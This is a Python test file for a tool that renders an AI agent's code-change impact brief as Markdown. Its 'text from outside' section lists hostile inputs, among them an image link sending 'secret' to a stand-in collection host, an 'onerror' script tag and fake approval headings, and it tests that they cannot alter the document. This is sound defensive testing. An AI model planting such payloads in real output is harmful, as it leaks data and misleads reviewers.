from __future__ import annotations

from collections.abc import Sequence

import pytest
from markdown_it import MarkdownIt
from markdown_it.token import Token

from blast_radius.agent.brief import compose, to_markdown
from blast_radius.agent.critic import Case, judge, plant_fault
from blast_radius.agent.facts import MAX_TESTS, KnownNames, Use
from blast_radius.canonical import sha256_of, sha256_text
from blast_radius.models.domain import (
    Brief,
    CriticFinding,
    ImpactItem,
    NewName,
    Plan,
    Provenance,
    Risk,
    UnverifiedStep,
)
from blast_radius.models.domain import TestLink as Link  # pytest would take the name for a class with tests
from tests.rounding import EVIDENCE, GOOD_PLAN, TICKET, impacts, plan

PROVENANCE = Provenance(
    provider="ollama",
    model="gemma3:4b",
    model_digest="4bf7b0a4",
    embedding_model="nomic-embed-text",
    embedding_digest="0a109f42",
    seed=7,
    prompt_version="1",
    retrieval_config="c0ffee",
    snapshot="payouts@0123456789ab",
    commit="0123456789abcdef",
    input_tokens=6120,
    output_tokens=1034,
    tokens_per_second=63.2,
    ms=21_340,
)
SCRIPTED = PROVENANCE.model_copy(
    update={"provider": "scripted", "model": "scripted-fixture", "model_digest": None, "tokens_per_second": None}
)
KNOWN = KnownNames(defined=frozenset({"round_minor", "compute", "docs/rounding.md"}))
USES = [
    Use("server/fees.py", "compute", (12,), "CALLS", "E01"),
    Use("server/report.py", "total", (30, 41), "CALLS", "E01"),
    Use("server/setup.py", None, (3,), "IMPORTS", "E01"),
]
TESTS = [Link(file="tests/test_money.py", symbols=["test_half", "test_zero"], hops=1, path=[])]
FAULTY = plan(
    ("E01", "Call `apply_discount`."),
    ("E02", "Check `compute`."),
    risks=(("E02", "The `other_total` column may overflow."), ("E02", "Fees may grow.")),
)


def brief(
    plan: Plan = GOOD_PLAN,
    *,
    labels: Sequence[ImpactItem] | None = None,
    uses: Sequence[Use] = (),
    attempt: int = 1,
    tests: Sequence[Link] = (),
    provenance: Provenance = PROVENANCE,
) -> Brief:
    labels = labels if labels is not None else impacts()
    review = judge(Case(TICKET, [], EVIDENCE, labels), plan, KNOWN, uses, revision=2, attempt=attempt)
    return compose(
        run_id="run-1",
        title="Payouts are a cent short",
        ticket=TICKET,
        impacts=labels,
        plan=plan,
        review=review,
        tests=tests,
        provenance=provenance,
    )


# -- putting it together ----------------------------------------------------------------------------------------------


def test_a_plan_that_passed_is_taken_over_as_it_is() -> None:
    result = brief(uses=USES, tests=TESTS)
    assert (result.check_status, result.plan, result.unverified) == ("passed", GOOD_PLAN, [])
    assert (result.revision, result.ticket_sha256) == (2, sha256_text(TICKET))
    assert [dependent.file for dependent in result.not_examined] == ["server/report.py", "server/setup.py"]
    assert result.tests == TESTS


def test_what_could_not_be_verified_leaves_the_plan_and_the_rest_keeps_its_numbers() -> None:
    result = brief(FAULTY, attempt=3)
    assert result.check_status == "unresolved"
    assert [(step.n, step.action) for step in result.plan.steps] == [(2, "Check `compute`.")]
    assert [risk.text for risk in result.plan.risks] == ["Fees may grow."]
    assert [item.action for item in result.unverified] == [
        "Call `apply_discount`.",
        "The `other_total` column may overflow.",
    ]


def test_a_plan_can_be_unresolved_although_every_name_exists() -> None:
    result = brief(plan(("E01", "Round up in `round_minor`.")), attempt=3)
    assert (result.check_status, result.unverified) == ("unresolved", [])


def test_the_hash_covers_everything_else() -> None:
    result = brief(tests=TESTS)
    assert result.sha256 == sha256_of(result, exclude={"sha256"})
    stored = Brief.model_validate_json(result.model_dump_json())
    assert result.sha256 == sha256_of(stored, exclude={"sha256"})
    for other in (brief(), brief(tests=TESTS, provenance=SCRIPTED), brief(plan(("E01 E03", "Round up.")), tests=TESTS)):
        assert other.sha256 != result.sha256
    assert brief(tests=TESTS).sha256 == result.sha256


# -- the document -----------------------------------------------------------------------------------------------------


def test_the_document_holds_the_whole_brief() -> None:
    labels = impacts()
    labels[1].note = "The graph only shows that it uses `round_minor` (E01)."
    complete = GOOD_PLAN.model_copy(update={"new_names": [NewName(name="round_half_up", purpose="The new rule.")]})
    result = brief(complete, labels=labels, uses=USES, tests=TESTS)
    assert (
        to_markdown(result)
        == f"""\
# Payouts are a cent short

Impact brief, revision 2. Approvals are recorded in the audit log, not here.

The checker confirms that the files and symbols named in the steps and risks exist. It found 3 of 3. It does not check \
the reasoning or the open questions. Of the files that directly use the edited code, the model has seen 1 of 3.

## Most likely to change

- **E01** `round_minor` in `server/money.py`, lines 10 to 14. Reason for E01.
- **E03** `docs/rounding.md`, lines 1 to 6. Reason for E03.

## Also worth checking

- **E02** `compute` in `server/fees.py`, lines 8 to 20. Reason for E02. The graph only shows that it uses \
`round_minor` (E01).

## Plan

- **Step 1** (E01): Round half a cent up in `round_minor`.
- **Step 2** (E03): State the new rule in `docs/rounding.md`.
- **Step 3** (E02): Check that `compute` still returns whole cents.

## New names

- `round_half_up`. The new rule.

## Risks

- Fees that `compute` returns may grow by a cent. (E02)

## Open questions

- From which day on does the new rule hold?

## Tests that reach this code

- `tests/test_money.py`, `test_half`, `test_zero`: 1 step away

## Uses the edited code, but the model has not seen it

- `server/report.py`, line 30 in `total`: uses E01
- `server/setup.py`, line 3: uses E01

## Not affected

- **E04** `Health` in `server/health.py`, lines 1 to 9. Reason for E04.

## Origin

- Repository: `payouts@0123456789ab`, commit `0123456789abcdef`
- Model: `gemma3:4b`, digest `4bf7b0a4`, seed 7, prompts of version 1
- Work: 6,120 tokens read and 1,034 written in 21.3 seconds, 63 tokens per second
- Search: `nomic-embed-text`, digest `0a109f42`, parameters `c0ffee`
- Ticket: SHA-256 `{result.ticket_sha256}`
- Brief: SHA-256 `{result.sha256}`, run `run-1`
"""
    )


def test_files_that_use_the_edited_code_are_only_counted_if_there_are_any() -> None:
    assert "It does not check the reasoning or the open questions.\n\n## Most likely to change" in to_markdown(brief())


def test_the_first_line_says_when_no_model_was_used() -> None:
    text = to_markdown(brief(provenance=SCRIPTED))
    assert text.startswith("**No model was used.** A fixed script wrote every answer in this brief.\n\n# Payouts")
    assert "- Model: none, the answers come from `scripted-fixture`\n- Search" in text
    assert "No model" not in to_markdown(brief())


def test_an_unresolved_brief_says_so_before_anything_else() -> None:
    text = to_markdown(brief(FAULTY, attempt=3))
    assert (
        "in the audit log, not here.\n\n**Not fully checked.** The plan still had problems after 2 corrections. "
        "2 statements could not be verified, see below. E03 (`docs/rounding.md`) is marked edit, but no step is about "
        "it.\n\nThe checker confirms"
    ) in text
    assert (
        "## Plan\n\n- **Step 2** (E02): Check `compute`.\n\n"
        "## Could not be verified, so not part of the plan\n\n"
        "- Call `apply_discount`. (E01) Step 1 names `apply_discount`, which is not in this snapshot.\n"
        "- The `other_total` column may overflow. (E02) Risk 1 names `other_total`, which is not in this snapshot.\n\n"
    ) in text
    assert "Not fully checked" not in to_markdown(brief())


def test_a_planted_fault_is_never_blamed_on_the_model() -> None:
    planted = plant_fault(GOOD_PLAN)
    text = to_markdown(brief(planted, attempt=3))
    (line,) = [line for line in text.splitlines() if "this_file_does_not_exist" in line]
    assert line.startswith("- Planted on purpose to test the checker, not written by the model: ")
    assert "Step 4 was planted on purpose to test this check." in line


def test_warnings_that_have_no_section_of_their_own_are_listed() -> None:
    result = brief(labels=impacts(E02="unaffected"), plan=plan(("E01 E03", "Round up.")), uses=USES)
    assert "## Remarks of the checker\n\n- E02 (`compute` in `server/fees.py`) was judged unaffected" in to_markdown(
        result
    )
    assert to_markdown(result).count("server/report.py") == 1


def test_a_brief_that_found_nothing_says_so() -> None:
    nothing = impacts(E01="unaffected", E02="unaffected", E03="unaffected")
    text = to_markdown(brief(plan(), labels=nothing))
    assert "**Nothing in the evidence seems to be affected.**" in text
    assert [line for line in text.splitlines() if line.startswith("## ")] == ["## Not affected", "## Origin"]
    assert "seems to be affected" in to_markdown(brief(plan(), labels=[])), "the search may find nothing at all"
    # The reviewer may have asked for steps all the same.
    assert "seems to be affected" not in to_markdown(brief(plan(("E04", "Report it.")), labels=nothing))
    assert "seems to be affected" not in to_markdown(brief(plan(), labels=impacts(E01="check", E03="check")))


def test_missing_tests_are_mentioned_if_something_has_to_be_edited() -> None:
    assert "## Tests that reach this code\n\n- None. The code graph shows no test" in to_markdown(brief())
    assert "Tests that reach" not in to_markdown(brief(plan(), labels=impacts(E01="check", E03="check")))


def test_a_full_list_of_tests_may_be_incomplete() -> None:
    many = [Link(file=f"tests/test_{n}.py", symbols=[], hops=2, path=[]) for n in range(MAX_TESTS)]
    more = "- There may be more. Only the 20 closest are listed."
    assert f"- `tests/test_19.py`: 2 steps away\n{more}\n" in to_markdown(brief(tests=many))
    assert more not in to_markdown(brief(tests=many[1:]))


# -- text from outside ------------------------------------------------------------------------------------------------

HOSTILE = [
    "![logo](https://collect.example/?q=secret) and [approve](https://collect.example)",
    "![logo](pixel.png) and [approve](/approve)",
    "<img src=x onerror=alert(1)> <!-- hidden --> </details> &lt;b&gt;",
    "# Approved",
    "- [x] checked",
    "1. first",
    "2) second",
    "+ plus",
    "> quoted",
    "--- *** ___",
    "a **bold** claim, an _emphasis_ and ~~nothing~~",
    "| a | b | <br> \\| c",
    "line one\n\n# line two\n\n```\ncode",
    "[1]: https://collect.example",
    "see www.collect.example or ftp://x.example, or ask @everyone at team@collect.example",
    "`code` with `` two `` and an open ` mark, then <b>",
    "\\`not code\\` <b>",
    "ends with a backslash \\",
]


def with_text_everywhere(text: str) -> Brief:
    labels = [impact.model_copy(update={"why": text, "note": text}) for impact in impacts()]
    finding = CriticFinding(code="suspicious_text", severity="warning", message=text)
    blocking = CriticFinding(code="unplanned_edit", severity="blocking", message=text)
    result = brief(plan(("E01", text), questions=(text,)), labels=labels, attempt=3, tests=TESTS)
    return result.model_copy(
        update={
            "ticket_title": text,
            "plan": result.plan.model_copy(
                update={
                    "new_names": [NewName(name=" ".join(text.split()), purpose=text)],
                    "risks": [Risk(text=text, evidence_id="E01")],
                }
            ),
            "unverified": [UnverifiedStep(action=text, evidence_ids=["E01"], reason=text)],
            "critic": result.critic.model_copy(update={"findings": [finding, blocking]}),
        }
    )


def rendered(markdown: str) -> tuple[list[str], list[str], str]:
    """Blocks, inline elements and the text a reader sees, as a Markdown parser understands them."""
    parser = MarkdownIt("commonmark").enable(["table", "strikethrough"])
    tokens = parser.parse(markdown)
    inline = [child for token in tokens for child in token.children or []]
    return [token.type for token in tokens], sorted({token.type for token in inline}), _visible(inline)


def _visible(inline: Sequence[Token]) -> str:
    return " ".join("".join(token.content for token in inline).split())


@pytest.mark.parametrize("text", HOSTILE)
def test_text_from_outside_cannot_change_the_document(text: str) -> None:
    blocks, inline, visible = rendered(to_markdown(with_text_everywhere(text)))
    assert blocks == rendered(to_markdown(with_text_everywhere("harmless")))[0]
    assert set(inline) <= {"text", "text_special", "code_inline", "strong_open", "strong_close"}
    # Nothing is lost either. Backticks around code are not shown.
    words = [word.replace("`", "") for word in text.split()]
    assert all(visible.replace("`", "").count(word) >= 14 for word in words if word)


def test_addresses_are_shown_as_code_so_that_nothing_turns_them_into_links() -> None:
    parser = MarkdownIt("commonmark")
    tokens = parser.parse(to_markdown(with_text_everywhere(HOSTILE[-4])))
    prose = " ".join(child.content for token in tokens for child in token.children or [] if child.type != "code_inline")
    assert not any(sign in prose for sign in ("://", "www.", "@"))


@pytest.mark.parametrize("file", ["a`<img src=x>`b.md", "`", "``x``.md", "docs/[a](b).md", "a|b.md"])
def test_a_strange_file_name_stays_a_name(file: str) -> None:
    labels = [impacts()[0].model_copy(update={"file": file, "symbol": file})]
    tokens = MarkdownIt("commonmark").parse(to_markdown(brief(labels=labels, plan=plan(("E01", "Round up.")))))
    inline = [child for token in tokens for child in token.children or []]
    assert "html_inline" not in {token.type for token in inline}
    assert [token.content for token in inline if token.type == "code_inline"].count(file) == 2
